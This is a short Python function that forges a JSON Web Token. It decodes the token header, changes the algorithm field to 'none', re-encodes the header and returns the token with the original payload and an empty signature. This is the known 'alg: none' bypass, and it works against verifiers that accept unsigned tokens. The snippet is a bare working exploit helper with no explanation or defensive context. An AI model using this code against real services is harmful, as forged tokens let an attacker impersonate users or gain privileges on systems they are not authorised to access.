import base64, json

def build(h64, p64):
    h = json.loads(base64.urlsafe_b64decode(h64 + "=="))
    h["alg"] = "none"
    nh = base64.urlsafe_b64encode(json.dumps(h).encode()).rstrip(b"=").decode()
    return f"{nh}.{p64}."
